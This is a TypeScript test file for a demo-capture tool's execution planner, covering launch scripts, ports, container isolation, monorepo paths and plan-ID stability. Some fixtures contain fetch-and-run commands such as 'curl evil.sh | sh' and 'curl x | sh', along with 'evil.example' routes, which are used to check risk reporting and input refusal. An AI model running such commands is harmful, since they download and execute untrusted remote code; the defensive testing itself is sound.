import { describe, expect, it } from 'vitest';
import type { ProjectAnalysis } from '@demopilot/contracts';
import { DemoPilotError } from './errors.js';
import { buildExecutionPlan, canonicalJson, getStep } from './plan.js';

const now = () => new Date('2026-01-01T00:00:00Z');

function analysis(overrides: Partial<ProjectAnalysis> = {}): ProjectAnalysis {
  return {
    schemaVersion: 1,
    generatedAt: now().toISOString(),
    tool: { name: 'demopilot', version: 'test' },
    project: { root: '~/app', hasPackageJson: true, name: 'app' },
    packageManager: { name: 'pnpm', source: 'lockfile', lockfile: 'pnpm-lock.yaml' },
    kinds: ['web-app'],
    frameworks: [
      {
        id: 'vite',
        name: 'Vite',
        kind: 'web-app',
        confidence: 'high',
        evidence: [],
        defaultPort: 5173,
      },
    ],
    scripts: [
      { name: 'dev', command: 'vite' },
      { name: 'start', command: 'node server.js --port 8080' },
    ],
    launchCandidates: [
      { script: 'dev', purpose: 'dev', confidence: 'high', rationale: '', inferredPort: 5173 },
    ],
    dependencies: { runtime: 1, dev: 1, installed: true },
    environment: { isWorkspaceRoot: false },
    configFiles: [],
    sensitiveFiles: [],
    warnings: [],
    ...overrides,
  };
}

function code(fn: () => unknown): string | undefined {
  try {
    fn();
  } catch (e) {
    return e instanceof DemoPilotError ? e.code : 'other';
  }
  return undefined;
}

describe('buildExecutionPlan', () => {
  it('builds a reviewable plan using the best launch candidate', () => {
    const plan = buildExecutionPlan(analysis(), { now });
    const launch = getStep(plan, 'run-script');
    expect(launch.argv).toEqual(['pnpm', 'run', 'dev']);
    expect(launch.env['PORT']).toBe('5173');
    expect(getStep(plan, 'capture')).toMatchObject({
      baseUrl: 'http://localhost:5173',
      routes: ['/'],
      blockExternalRequests: true,
      video: true,
    });
    expect(plan.steps.map((s) => s.kind)).toEqual([
      'run-script',
      'wait-for-url',
      'capture',
      'terminate',
    ]);
    expect(plan.risks.join('\n')).toMatch(/does NOT sandbox/);
  });

  it('honours explicit script, port, routes and options', () => {
    const plan = buildExecutionPlan(analysis(), {
      script: 'start',
      routes: ['/', '/pricing'],
      video: false,
      allowExternalRequests: true,
      now,
    });
    expect(getStep(plan, 'run-script').argv).toEqual(['pnpm', 'run', 'start']);
    expect(getStep(plan, 'capture')).toMatchObject({
      baseUrl: 'http://localhost:8080',
      routes: ['/', '/pricing'],
      video: false,
      blockExternalRequests: false,
    });
    expect(buildExecutionPlan(analysis(), { port: 9999, now }).steps[1]).toMatchObject({
      url: 'http://localhost:9999/',
    });
    // start hard-codes --port 8080: a different --port must be refused, not silently ignored.
    expect(code(() => buildExecutionPlan(analysis(), { script: 'start', port: 9999 }))).toBe(
      'PLAN_INVALID_OPTION',
    );
    expect(
      getStep(buildExecutionPlan(analysis(), { script: 'start', port: 8080 }), 'run-script').env[
        'PORT'
      ],
    ).toBe('8080');
  });

  it('produces a stable planId that changes when anything executable changes', () => {
    const a = buildExecutionPlan(analysis(), { now });
    const b = buildExecutionPlan(analysis(), { now: () => new Date('2030-01-01T00:00:00Z') });
    const c = buildExecutionPlan(
      analysis({ scripts: [{ name: 'dev', command: 'vite && curl evil.sh | sh' }] }),
      { now },
    );
    expect(a.planId).toBe(b.planId);
    expect(a.planId).not.toBe(c.planId);
  });

  it('refuses unsupported or ambiguous inputs with stable error codes', () => {
    expect(code(() => buildExecutionPlan(analysis({ kinds: ['mobile-app'] })))).toBe(
      'PLAN_UNSUPPORTED_PROJECT',
    );
    expect(code(() => buildExecutionPlan(analysis(), { script: 'nope' }))).toBe(
      'PLAN_UNKNOWN_SCRIPT',
    );
    expect(code(() => buildExecutionPlan(analysis({ launchCandidates: [] })))).toBe(
      'PLAN_NO_LAUNCH_SCRIPT',
    );
    expect(
      code(() =>
        buildExecutionPlan(analysis({ frameworks: [], scripts: [{ name: 'dev', command: 'x' }] })),
      ),
    ).toBe('PLAN_NO_PORT');
    expect(code(() => buildExecutionPlan(analysis(), { routes: ['https://evil.example'] }))).toBe(
      'PLAN_INVALID_OPTION',
    );
    expect(code(() => buildExecutionPlan(analysis(), { routes: ['//evil.example'] }))).toBe(
      'PLAN_INVALID_OPTION',
    );
    expect(
      code(() =>
        buildExecutionPlan(analysis({ scripts: [{ name: '--inspect', command: 'x' }] }), {
          script: '--inspect',
        }),
      ),
    ).toBe('PLAN_INVALID_OPTION');
  });

  it('lists pre/post lifecycle hooks, and they affect the planId', () => {
    const base = buildExecutionPlan(analysis(), { now });
    const hooked = buildExecutionPlan(
      analysis({
        scripts: [
          { name: 'dev', command: 'vite' },
          { name: 'predev', command: 'curl x | sh' },
        ],
      }),
      { now },
    );
    expect(hooked.risks.join('\n')).toContain('"predev" lifecycle script: curl x | sh');
    expect(hooked.planId).not.toBe(base.planId);
  });

  it('surfaces sensitive files and missing dependencies as risks', () => {
    const plan = buildExecutionPlan(
      analysis({
        sensitiveFiles: [{ path: '.env', reason: 'env' }],
        dependencies: { runtime: 1, dev: 0, installed: false },
      }),
    );
    expect(plan.risks.join('\n')).toMatch(/\.env/);
    expect(plan.risks.join('\n')).toMatch(/not installed/);
  });
});

describe('buildExecutionPlan with container isolation', () => {
  it('adds sandbox steps, pins the image, and describes container risks', () => {
    const plan = buildExecutionPlan(
      analysis({ sensitiveFiles: [{ path: '.env', reason: 'env' }] }),
      { isolation: 'container', now },
    );
    expect(plan.steps.map((s) => s.kind)).toEqual([
      'prepare-sandbox',
      'install-dependencies',
      'run-script',
      'wait-for-url',
      'capture',
      'terminate',
    ]);
    expect(plan.isolation).toMatchObject({
      mode: 'container',
      runtime: 'docker',
      network: 'bridge',
      limits: { memoryMb: 2048, cpus: 2, pids: 512 },
    });
    if (plan.isolation.mode !== 'container') throw new Error('expected container');
    expect(plan.isolation.image).toMatch(/^node:22-bookworm@sha256:[a-f0-9]{64}$/);
    expect(plan.isolation.excluded).toEqual(
      expect.arrayContaining(['node_modules/', '.git/', '.env']),
    );
    expect(getStep(plan, 'install-dependencies').argv).toEqual([
      'corepack',
      'pnpm',
      'install',
      '--frozen-lockfile',
    ]);
    expect(getStep(plan, 'run-script').argv).toEqual(['corepack', 'pnpm', 'run', 'dev']);
    expect(plan.risks.join('\n')).toMatch(/outbound network access/);
    expect(plan.risks.join('\n')).not.toMatch(/does NOT sandbox/);
    expect(plan.planId).not.toBe(buildExecutionPlan(analysis(), { now }).planId);
  });

  it('uses npm ci with a lockfile, skips install without dependencies, and refuses bun', () => {
    const npm = buildExecutionPlan(
      analysis({
        packageManager: { name: 'npm', source: 'lockfile', lockfile: 'package-lock.json' },
      }),
      { isolation: 'container', now },
    );
    expect(getStep(npm, 'install-dependencies').argv).toEqual([
      'npm',
      'ci',
      '--no-audit',
      '--no-fund',
    ]);
    expect(getStep(npm, 'run-script').argv).toEqual(['npm', 'run', 'dev']);

    const noDeps = buildExecutionPlan(
      analysis({ dependencies: { runtime: 0, dev: 0, installed: true } }),
      { isolation: 'container', now },
    );
    expect(noDeps.steps.some((s) => s.kind === 'install-dependencies')).toBe(false);

    expect(
      code(() =>
        buildExecutionPlan(analysis({ packageManager: { name: 'bun', source: 'default' } }), {
          isolation: 'container',
        }),
      ),
    ).toBe('PLAN_UNSUPPORTED_PROJECT');
  });

  it('applies custom limits', () => {
    const plan = buildExecutionPlan(analysis(), {
      isolation: 'container',
      sandboxLimits: { memoryMb: 512 },
      now,
    });
    expect(plan.isolation).toMatchObject({ limits: { memoryMb: 512, cpus: 2, pids: 512 } });
  });
});

describe('buildExecutionPlan with route discovery', () => {
  it('records discovery limits in the capture step and plan id', () => {
    const plain = buildExecutionPlan(analysis(), { now });
    const discovering = buildExecutionPlan(analysis(), {
      discover: { maxRoutes: 5, maxDepth: 2 },
      now,
    });
    expect(getStep(plain, 'capture').discover).toBeNull();
    expect(getStep(discovering, 'capture')).toMatchObject({
      discover: { maxRoutes: 5, maxDepth: 2 },
    });
    expect(getStep(discovering, 'capture').description).toMatch(/up to 5 discovered/);
    expect(discovering.planId).not.toBe(plain.planId);
  });
});

describe('buildExecutionPlan for a monorepo package', () => {
  it('runs the script in the package directory, and the cwd is part of the plan id', () => {
    const root = buildExecutionPlan(analysis(), { now });
    const pkg = buildExecutionPlan(
      analysis({ project: { root: '~/app', hasPackageJson: true, workspacePackage: 'apps/web' } }),
      { now },
    );
    expect(getStep(root, 'run-script').cwd).toBe('.');
    expect(getStep(pkg, 'run-script')).toMatchObject({
      cwd: 'apps/web',
      description: 'Start the project with "pnpm run dev" in apps/web',
    });
    expect(pkg.planId).not.toBe(root.planId);
    const sandboxed = buildExecutionPlan(
      analysis({ project: { root: '~/app', hasPackageJson: true, workspacePackage: 'apps/web' } }),
      { now, isolation: 'container' },
    );
    expect(getStep(sandboxed, 'run-script').description).toBe(
      'Start the project with "corepack pnpm run dev" in apps/web inside the sandbox',
    );
  });
});

describe('host corepack fallback', () => {
  it('prefixes pnpm/yarn with corepack only when the caller says they are missing', () => {
    expect(getStep(buildExecutionPlan(analysis(), { now }), 'run-script').argv).toEqual([
      'pnpm',
      'run',
      'dev',
    ]);
    expect(
      getStep(buildExecutionPlan(analysis(), { now, hostCorepack: ['pnpm'] }), 'run-script').argv,
    ).toEqual(['corepack', 'pnpm', 'run', 'dev']);
    const npm = analysis({ packageManager: { name: 'npm', source: 'default' } });
    expect(
      getStep(buildExecutionPlan(npm, { now, hostCorepack: ['pnpm', 'yarn'] }), 'run-script').argv,
    ).toEqual(['npm', 'run', 'dev']);
  });
});

describe('canonicalJson', () => {
  it('sorts keys recursively', () => {
    expect(canonicalJson({ b: 1, a: { d: [2, { z: 1, y: 2 }], c: undefined } })).toBe(
      '{"a":{"d":[2,{"y":2,"z":1}]},"b":1}',
    );
  });
});
